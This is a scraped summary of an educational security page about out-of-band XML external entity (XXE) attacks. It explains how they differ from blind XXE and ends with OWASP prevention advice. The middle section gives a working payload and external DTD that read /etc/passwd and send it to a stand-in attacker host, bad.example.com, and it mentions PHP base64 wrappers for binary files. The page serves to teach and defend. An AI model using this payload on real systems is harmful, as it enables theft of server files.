# Invicti - Out-of-band XML external entity (OOB XXE)
Source: https://www.invicti.com/learn/out-of-band-xml-external-entity-oob-xxe
Scraped: 2026-11-29

## OOB vs blind
OOB XXE: no immediate response to the payload; attack sent on one channel (HTTP request), results received on another (attacker-controlled HTTP server). Blind XXE (distinction Invicti draws): attacker gets NO response at all, reconstructs data step-by-step from app behavior / parser errors. In-band XXE -> DoS + SSRF; OOB XXE primary goal = sensitive data exfiltration.

## OOB example (parameter entities, inline + external DTD)
Request:
```
POST http://example.com/xml HTTP/1.1
<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE data [
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % dtd SYSTEM "http://bad.example.com/evil.dtd">
%dtd;
]>
<data>&send;</data>
```
evil.dtd:
```
<!ENTITY % all "<!ENTITY send SYSTEM 'http://bad.example.com/?collect=%file;'>">
%all;
```
Flow: (1) parser loads %file = /etc/passwd; (2) resolves %dtd, fetches evil.dtd; (3) %all creates general entity &send with a URL embedding %file; (4) &send processed -> request to attacker; (5) attacker logs it, reconstructs file.
Limitation: URL format limits binary files; work around with PHP wrappers (base64).

## Prevention
Block external entities in XML from untrusted sources. OWASP: disable processing of external DTDs; require only static local DTDs. If external DTDs needed, at least disable external entities within external DTDs. Do NOT rely on manual validation/sanitization. See OWASP XXE prevention cheat sheet.
